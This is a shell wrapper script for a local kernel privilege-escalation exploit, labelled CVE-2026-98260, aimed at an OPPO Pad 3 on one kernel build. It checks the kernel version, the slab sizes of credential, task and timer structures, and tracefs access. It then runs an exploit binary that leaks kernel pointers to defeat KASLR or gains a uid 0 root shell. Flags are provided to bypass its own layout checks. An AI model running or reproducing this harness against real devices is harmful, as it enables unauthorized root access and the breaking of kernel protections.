#!/system/bin/sh
# CVE-2026-98260 research wrapper for OPPO Pad 3 (OPD2405 / 6.1.157-android14-11).
#
# Runs the local `timer` binary with the checks that matter on this device:
# kernel prefix, slab layout (slabinfo -> sysfs fallback), tracefs writability.
#
#   sh cve98260.sh probe
#   sh cve98260.sh ids
#   sh cve98260.sh leak [seconds]
#
# options:
#   -t, --timer PATH    timer binary (default: next to this script)
#   -l, --log PATH      log file (default: /data/local/tmp/cve98260.log)
#   -b, --buffer KB     trace buffer before running (default: 16384)
#   -s, --serial S      label only (device selection happens on the host side)
#       --skip-slab     skip slab layout check
#       --any-kernel    skip kernel version check
#   -h, --help

set -u
export LC_ALL=C

SELF_DIR=$(dirname "$0")
TIMER=${TIMER:-$SELF_DIR/timer}
LOG=${LOG:-/data/local/tmp/cve98260.log}
BUFFER_KB=${BUFFER_KB:-16384}
KVER_RE=${KVER_RE:-^6\.1\.157-android14-11}
SERIAL=${SERIAL:-}
SKIP_SLAB=0
ANY_KERNEL=0
MODE=
SECS=

usage() {
  printf '%s\n' \
    "usage: sh cve98260.sh <probe|ids|leak> [seconds] [options]" \
    "" \
    "  probe            environment / slab / tracefs report" \
    "  ids              kmem event ids + record layouts" \
    "  leak [seconds]   leak kernel pointers, derive base/slide (default 5)" \
    "" \
    "  -t, --timer PATH   timer binary" \
    "  -l, --log PATH     log file" \
    "  -b, --buffer KB    trace buffer (default 16384)" \
    "  -s, --serial S     label only (host-side selection)" \
    "      --skip-slab    skip slab check" \
    "      --any-kernel   skip kernel check" \
    "  -f, --force        accepted for compatibility (no boot guard here)" \
    "  -h, --help"
}

log() {
  printf '%s\n' "$*"
  printf '%s\n' "$*" >>"$LOG" 2>/dev/null
}

die() {
  log "[-] $*"
  exit 1
}

slab_size() {
  v=$(grep "^$1 " /proc/slabinfo 2>/dev/null | tr -s ' ' | cut -d' ' -f4)
  if [ -n "${v:-}" ]; then
    printf '%s' "$v"
    return
  fi
  cat "/sys/kernel/slab/$1/object_size" 2>/dev/null
}

check_arch() {
  [ "$(uname -m)" = "aarch64" ] || die "unsupported arch: $(uname -m)"
}

check_kernel() {
  k=$(uname -r)
  log "[i] kernel: $k"
  if [ "$ANY_KERNEL" -eq 0 ]; then
    printf '%s\n' "$k" | grep -Eq "$KVER_RE" ||
      die "kernel not in supported range ($KVER_RE); use --any-kernel to override"
  fi
}

check_slab() {
  [ "$SKIP_SLAB" -eq 1 ] && { log "[i] slab check skipped"; return 0; }
  c=$(slab_size cred_jar)
  t=$(slab_size task_struct)
  p=$(slab_size posix_timers_cache)
  log "[i] slab: cred_jar=${c:-?} task_struct=${t:-?} posix_timers_cache=${p:-?}"
  if [ -z "${c:-}" ] || [ -z "${t:-}" ] || [ -z "${p:-}" ]; then
    log "[!] slab numbers unreadable from this uid; continuing without verification"
    return 0
  fi
  [ "$c" = "192" ] || die "cred_jar layout mismatch (got $c, want 192)"
  [ "$t" = "4800" ] || die "task_struct layout mismatch (got $t, want 4800)"
  [ "$p" = "264" ] || die "posix_timers_cache mismatch (got $p, want 264)"
}

check_trace() {
  TR=/sys/kernel/tracing
  [ -d "$TR" ] || die "tracefs not mounted at $TR"
  [ -w "$TR/tracing_on" ] || die "cannot write $TR/tracing_on"
  [ -w "$TR/trace_marker" ] || die "cannot write $TR/trace_marker"
  [ -w "$TR/events/kmem/rss_stat/enable" ] || die "cannot write rss_stat enable"
}

set_buffer() {
  [ -w /sys/kernel/tracing/buffer_size_kb ] || return 0
  echo "$BUFFER_KB" > /sys/kernel/tracing/buffer_size_kb 2>/dev/null
  cur=$(cat /sys/kernel/tracing/buffer_size_kb 2>/dev/null)
  log "[i] trace buffer: ${cur:-?} KB"
}

[ $# -gt 0 ] && [ "${1#-}" = "$1" ] && { MODE=$1; shift; }
[ $# -gt 0 ] && [ "${1#-}" = "$1" ] && { SECS=$1; shift; }

while [ $# -gt 0 ]; do
  case "$1" in
    -m|--mode) MODE=$2; shift 2 ;;
    -t|--timer) TIMER=$2; shift 2 ;;
    -l|--log) LOG=$2; shift 2 ;;
    -b|--buffer) BUFFER_KB=$2; shift 2 ;;
    -s|--serial) SERIAL=$2; shift 2 ;;
    -f|--force) FORCE=1; shift ;;
    --skip-slab) SKIP_SLAB=1; shift ;;
    --any-kernel) ANY_KERNEL=1; shift ;;
    -h|--help) usage; exit 0 ;;
    *) usage; exit 2 ;;
  esac
done

case "${MODE:-}" in
  root|shell|ids|leak|fake|probe|verify) ;;
  *) log "[-] unknown mode: ${MODE:-<none>}"; usage; exit 2 ;;
esac

# `verify` is the legacy name for the one-shot real-cred uid0 run.
[ "$MODE" = "verify" ] && MODE=root

[ -r "$TIMER" ] || die "timer binary not found: $TIMER"
[ -x "$TIMER" ] || chmod 755 "$TIMER" 2>/dev/null
[ -x "$TIMER" ] || die "timer is not executable: $TIMER"

log "================================================================"
log " CVE-2026-98260 | mode=$MODE"
log " model=$(getprop ro.product.model) device=$(getprop ro.product.device)"
log " uid=$(id -u 2>/dev/null) selinux=$(cat /proc/self/attr/current 2>/dev/null | tr -d '\n')"
[ -n "$SERIAL" ] && log " serial=$SERIAL (label only; selection is host-side)"
log "================================================================"

check_arch
check_kernel
if [ "$MODE" != "probe" ]; then
  check_slab
  check_trace
  set_buffer
fi

if [ "$MODE" = "root" ]; then
  log "[*] exec: $TIMER   (default: one-shot uid0)"
  "$TIMER" 2>&1 | while IFS= read -r line; do log "$line"; done
  rc=$?
elif [ "$MODE" = "probe" ] && [ -x "$SELF_DIR/recon" ]; then
  log "[*] exec: $SELF_DIR/recon probe"
  "$SELF_DIR/recon" probe 2>&1 | while IFS= read -r line; do log "$line"; done
  rc=$?
elif [ -n "${SECS:-}" ]; then
  log "[*] exec: $TIMER $MODE ${SECS:-}"
  "$TIMER" "$MODE" "$SECS" 2>&1 | while IFS= read -r line; do log "$line"; done
  rc=$?
else
  "$TIMER" "$MODE" 2>&1 | while IFS= read -r line; do log "$line"; done
  rc=$?
fi

log "[i] exit=$rc"
log "[i] log: $LOG"
exit $rc
